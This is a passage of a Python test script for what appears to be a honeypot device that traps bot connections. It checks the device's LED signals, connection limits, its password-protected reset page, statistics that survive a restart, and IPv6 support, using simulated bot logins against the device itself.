    check(4 in before and before[-1] == green, f"blinks blue without network, then green: {before}")
    s = connect(6379, source(0))
    time.sleep(1)
    check(seen()[len(before):] == [red, off, green], f"red flash for a catch: {seen()[len(before):]}")
    before = seen()
    s.sendall(b"INFO\r\n")
    time.sleep(1)
    check(seen()[len(before):] == [white, off, green], f"white flash for a command: {seen()[len(before):]}")
    held, half = [], stats()["max"] // 2
    for goal, color in ((half - 2, green), (half - 1, yellow), (2 * half - 2, yellow), (2 * half - 1, purple)):
        while len(held) < goal:
            held.append(connect(22, source(1 + len(held) // 4)))
        time.sleep(1)
        check(seen()[-1] == color, f"{goal + 1} stuck: colour {seen()[-1]}")
    before = seen()
    time.sleep(2)
    check(seen() == before, "steady while nothing happens")
    for h in held:
        h.close()
    time.sleep(2)
    check(seen()[-1] == green, "green again when they left")


def persist():
    s = connect(6379, source(0))
    s.sendall(b"INFO keepme\r\n")
    time.sleep(1.5)
    s.close()
    head, _ = http(b"GET /reset HTTP/1.1\r\nHost: x\r\n\r\n")
    check(b"303" in head and b"Location: /\r\n" in head, "/reset leads back to the page")
    s = stats()
    check(s["caught"] == s["wasted"] == s["now"] == 0 and not s["log"] and not s["top"] and not s["typed"] and not s["ran"], "/reset clears everything")

    held = [connect(p, source(1)) for p in (22, 23, 6379)]
    held[2].sendall(b"INFO keepme\r\nAUTH keepme\r\n")
    time.sleep(2)
    http(b"GET /reset HTTP/1.1\r\nHost: x\r\n\r\n")
    s = stats()
    check(s["now"] == s["caught"] == 3 and s["wasted"] < 3, f"/reset keeps stuck bots: now {s['now']}, caught {s['caught']}")
    check(b"401" in http(b"GET /reset HTTP/1.1\r\n\r\n", auth=b"")[0] and stats()["caught"] == 3, "/reset without password does nothing")
    decoy = connect(80, source(1))
    decoy.sendall(b"GET /reset HTTP/1.1\r\nHost: x\r\n\r\n")
    time.sleep(0.5)
    check(stats()["caught"] == 4, "/reset on port 80 is just a trap")
    held[2].sendall(b"INFO again\r\nAUTH bob s3cret\r\n")
    time.sleep(1)
    held[2].close()
    time.sleep(5)  # longer than the save interval of the Linux build
    json.dump(stats(), open(a.console + ".saved", "w"))


def restored():
    old, s = json.load(open(a.console + ".saved")), stats()
    check(s["up"] < 30 and s["now"] == 0, f"restarted, up {s['up']} s")
    check(s["caught"] == old["caught"] == 4, f"caught survives: {s['caught']}")
    check(old["wasted"] - 16 <= s["wasted"] <= old["wasted"] and s["wasted"] > 0, f"wasted time survives: {old['wasted']} s, now {s['wasted']} s")
    check([t[4] for t in s["traps"]] == [t[4] for t in old["traps"]], "counts per trap survive")
    totals = [[t[6] for t in x["traps"]] for x in (old, s)]
    check(sum(totals[1]) > 0 and all(o - 5 <= n <= o for o, n in zip(*totals)) and abs(sum(totals[1]) - s["wasted"]) <= len(totals[1]),
          f"total time per trap survives: {[t for t in totals[1] if t]}, together {s['wasted']} s")
    check(s["top"] == old["top"] and s["top"], f"longest visits survive: {s['top']}")
    check([e[1:] for e in s["log"]] == [e[1:] for e in old["log"]] and all(0 <= e[0] < 60 for e in s["log"]),
          f"events survive, newest {s['log'][0][0]} s ago")
    check(all(s[k] == old[k] and s[k] for k in ("pass", "ran", "logins", "commands")) and [e[1:] for e in s["typed"]] == [e[1:] for e in old["typed"]],
          f"passwords and commands survive: {s['pass']} {s['ran']}")


def damaged():
    s = stats()
    check(s["caught"] == 0 and not s["log"], "damaged flash: starts empty")
    connect(22).close()
    check(wait_for(lambda: stats()["caught"] == 1, 5) is not None, "and still works")


def ipv6():
    def address():
        out = subprocess.run(["ping", "-6", "-c2", "-W1", "ff02::1%" + a.dev], capture_output=True, text=True).stdout
        macs = [w.rstrip(":").split("%")[0] for w in out.split() if w.startswith("fe80")]
        for link in macs:
            host = "fd99::" + link.removeprefix("fe80::")
            try:
                connect(a.page, host=host, timeout=2).close()
                return host
            except OSError:
                pass
    host = None
    for _ in range(10):
        host = host or address()
    check(host is not None, f"address by router advertisement: {host}")
    if host is None:
        return
    held = [connect(22, host=host) for _ in range(12)]
    time.sleep(1.5)
    s = stats(host)
    check(s["now"] == 8 and s["away"] == 4, f"limit works: now {s['now']}, away {s['away']}")
    own = held[0].getsockname()[0]
    check(s["bots"][0][3] == own, f"full IPv6 address shown: {s['bots'][0][3]}")
    check(stats()["now"] == 8, "IPv4 works next to it")


if wait_for(lambda: stats(), 40) is None:
    check(False, "board answers")
    sys.exit(1)
globals()[a.group]()
sys.stdout.flush()
os._exit(1 if failed else 0)
